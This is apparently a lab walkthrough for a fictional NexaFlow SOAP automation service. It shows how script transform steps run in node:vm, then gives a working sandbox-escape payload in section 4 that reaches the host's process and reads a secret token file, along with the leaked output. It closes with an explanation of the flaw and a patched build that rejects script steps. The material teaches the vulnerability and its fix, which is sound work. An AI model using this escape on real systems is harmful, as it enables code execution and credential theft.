# Walkthrough: SOAP transform script steps (SOAP-08)

**Engine:** node:vm on Node.js 22 (worker `api-soap-transform`) · **Account:** `priya.raman` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/AutomationService`

`xmllint --format -` (package `libxml2-utils`) indents the responses.

## 1. Read the step types

Sign in as `priya.raman` and copy the key from **My account → API access**. `RunTransforms` *applies a pipeline
of transform steps to the latest record of an event and returns the result*. The WSDL describes a step:

```bash
curl -s 'http://127.0.0.1:8580/soap/AutomationService?wsdl' \
  | sed -n '/name="TransformStep"/,/<\/xsd:complexType>/p;/name="StepKind"/,/<\/xsd:simpleType>/p'
```

```xml
      <xsd:complexType name="TransformStep">
        <xsd:annotation>
          <xsd:documentation>One step of the pipeline. map renames fields (field from= to=), set adds a constant
            value (field name= with the value as text), pick keeps only the listed fields (field name=). script steps
            (pipelines created before 2.0) compute the record with an expression in source: record and event are
            available and the expression returns the new record object.</xsd:documentation>
        </xsd:annotation>
        <xsd:sequence>
          <xsd:element name="field" type="tns:StepField" minOccurs="0" maxOccurs="50"/>
          <xsd:element name="source" type="xsd:string" minOccurs="0"/>
        </xsd:sequence>
        <xsd:attribute name="kind" type="tns:StepKind" use="required"/>
      </xsd:complexType>
      <xsd:simpleType name="StepKind">
        <xsd:restriction base="xsd:string">
          <xsd:enumeration value="map"/>
          <xsd:enumeration value="set"/>
          <xsd:enumeration value="pick"/>
          <xsd:enumeration value="script"/>
        </xsd:restriction>
      </xsd:simpleType>
```

## 2. Run a declarative pipeline

```bash
curl -s http://127.0.0.1:8580/soap/AutomationService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:automation#RunTransforms"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --format -
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:nexaflow:automation">
  <soap:Body>
    <a:RunTransforms>
      <event>invoice.paid</event>
      <steps>
        <step kind="map"><field from="invoice_number" to="reference"/><field from="amount" to="value"/></step>
        <step kind="set"><field name="source">nexaflow</field></step>
        <step kind="pick"><field name="reference"/><field name="value"/><field name="source"/></step>
      </steps>
    </a:RunTransforms>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <tns:RunTransformsResponse xmlns:tns="urn:nexaflow:automation">
      <event>invoice.paid</event>
      <record>
        <field name="reference">INV-2026-0173</field>
        <field name="value">1251.88</field>
        <field name="source">nexaflow</field>
      </record>
      <stepsApplied>3</stepsApplied>
    </tns:RunTransformsResponse>
  </soap:Body>
</soap:Envelope>
```

## 3. A script step

The same request with one script step instead of the three declarative ones:

```xml
      <steps>
        <step kind="script"><source>({ ...record, gross: record.amount * 1.2 })</source></step>
      </steps>
```

```xml
      <record>
        <field name="invoice_number">INV-2026-0173</field>
        <field name="customer">Quayside Interiors</field>
        <field name="amount">1251.88</field>
        <field name="currency">GBP</field>
        <field name="paid_at">2026-12-03T13:07:00Z</field>
        <field name="method">CHAPS</field>
        <field name="gross">1502.256</field>
      </record>
```

The expression ran: it is JavaScript, and its value became the record.

## 4. Leave the context

The script runs in a `node:vm` context. Its global object is new, but `this.constructor` is still an `Object`
created by the host, so `this.constructor.constructor` is the host's `Function`, which returns the real
`process`:

```bash
curl -s http://127.0.0.1:8580/soap/AutomationService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:automation#RunTransforms"' \
  -H 'X-API-Key: <your key from /account>' \
  --data-binary @- <<'EOF' | xmllint --format -
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:nexaflow:automation">
  <soap:Body>
    <a:RunTransforms>
      <event>invoice.paid</event>
      <steps>
        <step kind="script"><source>({ token: this.constructor.constructor('return process')().mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8') })</source></step>
      </steps>
    </a:RunTransforms>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <tns:RunTransformsResponse xmlns:tns="urn:nexaflow:automation">
      <event>invoice.paid</event>
      <record>
        <field name="token">3af12cdd6a9e21764d2fc66a5ca2be17
</field>
      </record>
      <stepsApplied>1</stepsApplied>
    </tns:RunTransformsResponse>
  </soap:Body>
</soap:Envelope>
```

The lab page reports *The rendering node's private token was read and returned by api.soap.transform*. The token
changes with every reset.

## 5. Why it works

NexaFlow reads the steps into a list (`{kind, fields}` or `{kind, source}`), loads the latest `invoice.paid`
record and sends both to the automation service. `vulnerableRun()` applies the steps in order; for a script step
`runScript()` calls `vm.runInNewContext(source, {event, record}, {timeout: 1000})`. `node:vm` separates global
variables, not the process: any object that leads to the host's `Function` constructor leads to `process`,
`require` and the file system.

## 6. The fix

Switch to the patched build and repeat step 4:

```xml
<soap:Fault><faultcode>soap:Client</faultcode><faultstring xml:lang="en">Step 1: script steps are not supported. Use map, set or pick.</faultstring><detail><nf:error xmlns:nf="urn:nexaflow:faults"><nf:code>rejected</nf:code></nf:error></detail></soap:Fault>
```

`secureRun()` knows only the declarative steps: map, set and pick are data that rename, add or keep fields, and
nothing in a step is ever run as JavaScript. The pipeline of step 2 gives the same record as before.
